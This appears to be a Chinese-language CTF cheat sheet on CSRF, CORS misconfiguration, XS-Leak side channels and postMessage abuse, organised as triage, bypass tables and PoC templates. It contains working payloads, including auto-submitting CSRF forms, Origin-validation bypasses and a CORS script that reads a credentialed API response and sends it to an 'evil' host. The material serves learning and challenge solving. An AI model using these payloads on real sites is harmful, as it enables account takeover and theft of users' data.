---
title: CTF Web - CSRF / CORS / XS-Leak
categories:
  - web
topics:
  - CSRF
  - CORS
  - XS-Leak
  - SameSite
  - postMessage
  - 跨源侧信道
signals:
  - 状态变更接口
  - Access-Control-Allow-Origin
  - 跨站请求
  - window.length
  - 缓存探测
load_when: 题目有状态变更接口、CORS 配置、跨源读取，或需要用侧信道泄露跨站信息。
---

# CTF Web - CSRF / CORS / XS-Leak

> **适用版本**: 现代浏览器（Chrome 120+ / Firefox 120+）、SameSite 默认 Lax、CORB/ORB
> **最后更新**: 2026-11-29
> **覆盖**: CSRF 与 token 绕过、CORS 错误配置、XS-Leak 常用信道、postMessage、组合利用
> **参考**: Practical CTF（Jorian Woltjer）、PortSwigger、OWASP

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 改密码/改邮箱/转账等接口无 CSRF token。
- 响应头 `Access-Control-Allow-Origin` 反射 `Origin`。
- 题目提供 bot（访问 URL），典型 XS-Leak/CSRF 场景。
- 有 `postMessage` 监听、`document.domain`。

### 5 分钟检查清单

```bash
# 1. 抓改状态请求，去掉 token 重放
# 2. 看 CORS 头：是否反射 Origin、是否带 credentials
# 3. 看 Cookie：SameSite 属性
# 4. 有 bot 时：能访问什么、flag 在哪
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 无 token 也能改状态 | CSRF |
| `ACAO: *` + credentials | CORS 配置错误（浏览器会拒绝 `*`+credentials，需反射） |
| 反射 Origin | 可跨源读 |
| bot 只访问同源 | XS-Leak 侧信道 |
| `window.length` 可控 | frame counting |

## 核心知识点

### 1. CSRF 基础

条件：可预测的请求 + 浏览器自动带凭证（Cookie）+ 无不可预测参数。

```html
<form action="https://target/change" method="POST">
  <input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

SameSite 影响：

- `Lax`：跨站 POST 不带 Cookie，但顶层 GET 导航带。
- `None`：必须 `Secure`，跨站带。
- `Strict`：都带不了（仍有例外如 2 分钟内的 Lax+POST）。

### 2. Token 绕过

| 缺陷 | 绕过 |
| --- | --- |
| 只校验存在 | 随便填 |
| token 未绑定用户 | 用自己账号的 token |
| token 在 URL/Referer | 泄露后复用 |
| 双提交 Cookie | 子域可写 Cookie 时覆盖 |
| 只校验 GET | 换 POST/`_method` |
| Referer 白名单 | `https://target.com.evil.com`、`target.com@evil.com` |
| JSON 接口 | `enctype=text/plain` 构造 JSON CSRF |

### 3. CORS 错误配置

危险组合：

```http
Access-Control-Allow-Origin: https://evil.com   # 反射 Origin
Access-Control-Allow-Credentials: true
```

利用：

```js
fetch("https://target/api/me", {credentials: "include"})
  .then(r => r.text()).then(console.log)
```

绕过 Origin 校验：

- 后缀匹配：`https://target.com.evil.com`。
- 前缀：`https://eviltarget.com`。
- `null`：`<iframe sandbox srcdoc>` 或 `data:` 页面。
- 子域接管/`document.domain`。

注意：`ACAO: *` 与 credentials 不兼容；若只泄露公开数据，`*` 仍可读。

### 4. XS-Leak 常用信道

| 信道 | 原理 |
| --- | --- |
| Frame counting | `window.length` 跨源可读 |
| onload/onerror 时序 | 资源是否存在/大小 |
| 缓存探测 | `performance`/重复加载时间 |
| CSP 违规 | 混合内容/报告 |
| CORB/ORB | 响应类型差异 |
| `:target`/`history.length` | 页面内状态 |
| connection pool | 占满 socket 测时序 |
| `window.open` + `noopener` | 引用关系 |
| `postMessage` | 监听器行为差异 |

示例（frame counting）：

```html
<iframe src="https://target/search?q=flag" onload="leak()"></iframe>
<script>
function leak() {
  // 结果页若有 N 个 iframe，window.frames[0].length === N
  console.log(window.frames[0].length);
}
</script>
```

### 5. postMessage

- 监听器未校验 `event.origin` → 任意源发消息。
- `targetOrigin` 为 `*` → 泄露给任意监听者。
- 结合 `iframe` 读响应。

```js
// 攻击页
const w = window.open("https://target");
w.postMessage({type: "getFlag"}, "*");
```

### 6. 浏览器策略要点

- CORB/ORB 阻止跨源读 JSON/HTML。
- `Cross-Origin-Opener-Policy` 切断 `window.opener`。
- `Cross-Origin-Resource-Policy` 阻止嵌入。
- `Sec-Fetch-Site` 可用于服务端判断。
- 私有网络访问（PNA）限制公网访问内网。

## 攻击链与解题流程

### Step 1：确定目标动作

- CSRF：让 bot 执行状态变更。
- CORS：跨源读敏感接口。
- XS-Leak：逐位泄露跨源数据。

### Step 2：确认前提

- bot 的 Cookie/权限。
- 是否有 CSRF token、SameSite 设置。
- 是否有可注入的 HTML/JS（XSS 可绕过很多限制）。

### Step 3：构造 PoC

CSRF：

```html
<form id=f action="https://target/change" method=POST>
<input name=email value=evil>
</form><script>f.submit()</script>
```

CORS：

```html
<script>
fetch("https://target/api/flag", {credentials:"include"})
 .then(r=>r.text()).then(t=>location="//evil/?"+btoa(t));
</script>
```

### Step 4：自动化泄露

- 逐字符二分/正则。
- 利用 bot 访问多次。
- 结果外带（DNS/HTTP 日志）。

## 常见变体与绕过

- **SameSite=Lax 的 GET**：把状态变更做成 GET。
- **`_method=PUT`**：绕过只限制 POST 的防护。
- **JSON CSRF**：`text/plain` 表单 + 后端宽松解析。
- **CORS + `null`**：sandbox iframe。
- **XSS 优先**：有 XSS 时 CSRF token 可读。
- **Service Worker**：持久化拦截。
- **缓存投毒**：配合 XS-Leak 放大。

## 工具与脚本模板

### CORS 检测

```bash
curl -s -D- -o /dev/null https://target/api \
  -H 'Origin: https://evil.com'
# 看 ACAO / ACAC
```

### CSRF PoC 生成（Burp）

```text
右键请求 → Engagement tools → Generate CSRF PoC
```

### 逐字符 XS-Leak

```python
# 伪代码：bot 访问带 payload 的页面，按响应差异判断
for c in charset:
    payload = f"<iframe src='https://target/?q=flag{{{c}' onload='...'>"
    submit_to_bot(payload)
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| `*` + credentials | 浏览器拒绝 | 需反射具体 Origin |
| SameSite 阻止 | 请求无 Cookie | 用顶层 GET/`Lax+POST` 窗口 |
| 只测 GET | 实际是 POST | 换方法/`_method` |
| 忽略 preflight | 自定义头触发 OPTIONS | 用简单请求 |
| XS-Leak 时序噪声 | 结果不稳 | 多次采样/统计 |
| bot 不出网 | 外带失败 | 用同域跳转/日志 |

## 进阶方向

- 浏览器缓存与连接池侧信道。
- COOP/COEP 绕过。
- 客户端原型链污染 + CSRF。
- 0-click XS-Leak（Spectre 类）。

## 参考来源

- [Practical CTF - XS-Leaks](https://book.jorianwoltjer.com/web/client-side/xs-leaks) — 访问于 2026-11-29
- [Practical CTF - CSRF](https://book.jorianwoltjer.com/web/client-side/cross-site-request-forgery-csrf) — 访问于 2026-11-29
- [PortSwigger - CSRF](https://portswigger.net/web-security/csrf) — 访问于 2026-11-29
- [PortSwigger - CORS](https://portswigger.net/web-security/cors) — 访问于 2026-11-29
- [OWASP CSRF](https://owasp.org/www-community/attacks/csrf) — 访问于 2026-11-29
- [XS-Leaks Wiki](https://xsleaks.dev/) — 访问于 2026-11-29
